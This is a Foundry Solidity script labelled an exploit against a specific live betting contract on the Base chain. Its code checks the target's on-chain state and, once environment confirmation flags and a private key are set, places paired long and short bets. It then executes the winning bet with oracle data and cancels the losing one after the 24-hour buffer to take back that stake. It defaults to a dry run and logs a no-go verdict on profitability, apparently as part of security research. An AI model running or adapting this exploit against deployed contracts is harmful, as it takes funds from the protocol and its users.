// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IGameX {
    function paused() external view returns (bool);
    function token() external view returns (address);
    function pyth() external view returns (address);
    function lockedLiquidity() external view returns (uint256);
    function nextBetId() external view returns (uint256);
    function leverage() external view returns (uint16);
    function minBet() external view returns (uint256);
    function maxBet() external view returns (uint256);
    function maxUtilizedLiquidity() external view returns (uint256);
    function cancelBuffer() external view returns (uint24);
    function placeBet(uint256 amount, bytes8 pair, uint256 interval, bool isLong) external returns (uint256 betId);
    function executeBet(uint256 betId, bytes calldata openPriceVaa, bytes calldata closePriceVaa) external payable;
    function cancelBet(uint256 betId) external;
    function betIds(uint256) external view returns (uint256 amount, uint256 payout, uint64 startTime, uint64 endTime, int64 openPrice, int64 closePrice, address user, bytes8 pair, bool isLong, bool active);
}
interface IPythX { function getUpdateFee(bytes[] calldata) external view returns (uint256); }
interface IAggregatorX { function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80); }
interface IV2X { function getReserves() external view returns (uint112, uint112, uint32); }

/// @notice EX-360 CoChilli paired-bet selective-cancel exploit.
/// Default mode is READ-ONLY DRY-RUN (no key, no tx). Broadcast requires double
/// confirmation env gates plus PRIVATE_KEY, and only sends one stage per run
/// because the exploit spans >24h (place -> execute winner after interval ->
/// cancel loser after cancelBuffer=86400s).
contract CochilliRiskFree is Script {
    address constant GAME = 0x119C8F1a2A05304ba5A2C0507D3192A539000F94;
    address constant OLD_TOSHI = 0x8544FE9D190fD7EC52860abBf45088E81Ee24a8c;
    address constant NEW_TOSHI = 0xAC1Bd2486aAf3B5C0fc3Fd868558b082a531B2B4;
    address constant PYTH = 0x8250f4aF4B972684F7b336503E2D6dFeDeB1487a;
    address constant DEEP_PAIR = 0x58D3Cd60861d1350A0b5b3b52600BbFC48344836;
    address constant ETH_USD_FEED = 0x71041dddad3595F9CEd3DcCFBe3D1F4b0a16Bb70;
    bytes8 constant PAIR = bytes8(0x4254435553440000);
    bytes32 constant H_GAME = 0xF0E64f2442efb9b900C084c3BD9Bb0531b2a5C4f98b6e22a5491726c8add36de;
    bytes32 constant H_OLD_TOSHI = 0x5101EA92e9F4AfBCe0EaeCb4D94348eC49D2A3e30fc26d859c7d12ef6a447e01;

    function _eq(string memory a, string memory b) internal pure returns (bool) { return keccak256(bytes(a)) == keccak256(bytes(b)); }

    function run() external {
        require(block.chainid == 8453, "wrong chain: Base 8453 required");
        require(GAME.codehash == H_GAME, "CochilliGameBeta codehash changed");
        require(OLD_TOSHI.codehash == H_OLD_TOSHI, "old TOSHI codehash changed");
        IGameX game = IGameX(GAME);
        require(game.token() == OLD_TOSHI, "game token changed");
        require(game.pyth() == PYTH, "pyth changed");
        require(game.leverage() == 1700, "leverage changed");
        require(game.minBet() == 700_000e18, "minBet changed");
        require(game.maxBet() == 5_000_000e18, "maxBet changed");
        require(game.maxUtilizedLiquidity() == 17_000_000e18, "maxUtilizedLiquidity changed");
        require(game.cancelBuffer() == 86_400, "cancelBuffer changed");
        bool paused = game.paused();
        uint256 oldBal = IERC20X(OLD_TOSHI).balanceOf(GAME);
        uint256 newBal = IERC20X(NEW_TOSHI).balanceOf(GAME);
        uint256 locked = game.lockedLiquidity();
        uint256 avail = game.maxUtilizedLiquidity() - locked;

        // Live coarse USD upper bound from deepest V2 pool + Chainlink ETH/USD (8 decimals)
        (, int256 ans,, uint256 updatedAt,) = IAggregatorX(ETH_USD_FEED).latestRoundData();
        (uint112 r0, uint112 r1,) = IV2X(DEEP_PAIR).getReserves(); // token0 WETH, token1 TOSHI
        uint256 valueUsd8 = oldBal * uint256(r0) * uint256(ans) / (uint256(r1) * 1e18);

        console2.log("chainid", block.chainid);
        console2.log("block.timestamp", block.timestamp);
        console2.log("game_codehash_ok", GAME.codehash == H_GAME ? 1 : 0);
        console2.log("paused", paused ? 1 : 0);
        console2.log("lockedLiquidity", locked);
        console2.log("availableLiquidity", avail);
        console2.log("game_old_toshi_balance", oldBal);
        console2.log("game_new_toshi_stranded", newBal);
        console2.log("eth_usd_updatedAt", updatedAt);
        console2.log("max_old_toshi_value_usd_approx_x1e8", valueUsd8);
        console2.log("NO-GO: max exit value < $1.1, max net after costs ~$0.89; see ../REPORT.md");

        string memory stage = vm.envOr("STAGE", string("preflight"));
        bool confirmed = _eq(vm.envOr("CONFIRM_BROADCAST", string("")), "YES")
            && _eq(vm.envOr("ALLOW_NOGO_EX360", string("")), "YES");

        if (!confirmed) {
            console2.log("DRY-RUN (default): read-only preflight only, no key read, no transaction sent");
            console2.log("stages: STAGE=place (approve+paired placeBet) -> wait interval 60s+ -> STAGE=execute BET_ID=<winning side> with OPEN_PRICE_VAA/CLOSE_PRICE_VAA -> wait >86400s -> STAGE=cancel BET_ID=<losing side>");
            console2.log("ORACLE NOTE: live Pyth PNAU payload acquisition UNVERIFIED; legacy VAA rejected InvalidUpdateData");
            console2.log("DRY-RUN COMPLETE");
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY"); // env only, never printed
        address sender = vm.addr(pk);
        console2.log("broadcast sender", sender);
        console2.log("stage", stage);

        if (_eq(stage, "place")) {
            require(!paused, "game paused");
            uint256 stake = vm.envOr("STAKE_WEI", uint256(5_000_000e18));
            require(stake >= game.minBet() && stake <= game.maxBet(), "stake out of [minBet,maxBet]");
            uint256 payout = stake * uint256(game.leverage()) / 1000;
            require(avail >= 2 * payout, "insufficient unlocked capacity for paired bets (need 2*payout)");
            require(IERC20X(OLD_TOSHI).balanceOf(sender) >= 2 * stake, "insufficient old TOSHI for both stakes");
            uint256 nextBefore = game.nextBetId();
            console2.log("placing pair stake_each", stake);
            console2.log("expected bet ids (long,short)", nextBefore, nextBefore + 1);
            vm.startBroadcast(pk);
            IERC20X(OLD_TOSHI).approve(GAME, type(uint256).max);
            uint256 longId = game.placeBet(stake, PAIR, 60, true);
            uint256 shortId = game.placeBet(stake, PAIR, 60, false);
            vm.stopBroadcast();
            console2.log("placed longId", longId);
            console2.log("placed shortId", shortId);
        } else if (_eq(stage, "execute")) {
            require(!paused, "game paused");
            uint256 betId = vm.envUint("BET_ID");
            (uint256 a, uint256 p, uint64 st, uint64 et, int64 op, int64 cp, address u, bytes8 pr, bool il, bool ac) = game.betIds(betId);
            require(ac, "bet inactive");
            require(uint256(et) < block.timestamp, "bet not ended");
            bytes memory openVaa = vm.envBytes("OPEN_PRICE_VAA");
            bytes memory closeVaa = vm.envBytes("CLOSE_PRICE_VAA");
            bytes[] memory one = new bytes[](1);
            one[0] = openVaa;
            uint256 feeOpen = IPythX(PYTH).getUpdateFee(one);
            one[0] = closeVaa;
            uint256 feeClose = IPythX(PYTH).getUpdateFee(one);
            uint256 fee = feeOpen + feeClose;
            require(sender.balance >= fee, "insufficient ETH for Pyth update fee");
            console2.log("executing betId", betId);
            console2.log("pyth_fee_total_wei", fee);
            vm.startBroadcast(pk);
            game.executeBet{value: fee}(betId, openVaa, closeVaa);
            vm.stopBroadcast();
            console2.log("executed betId", betId);
        } else if (_eq(stage, "cancel")) {
            uint256 betId = vm.envUint("BET_ID");
            (uint256 a, uint256 p, uint64 st, uint64 et, int64 op, int64 cp, address u, bytes8 pr, bool il, bool ac) = game.betIds(betId);
            require(ac, "bet inactive");
            require(u == sender, "bet does not belong to sender");
            require(uint256(et) + uint256(game.cancelBuffer()) < block.timestamp, "cancelBuffer not passed");
            console2.log("cancelling losing betId", betId);
            vm.startBroadcast(pk);
            game.cancelBet(betId);
            vm.stopBroadcast();
            console2.log("cancelled betId", betId);
        } else {
            revert("unknown STAGE: use place|execute|cancel");
        }
    }
}
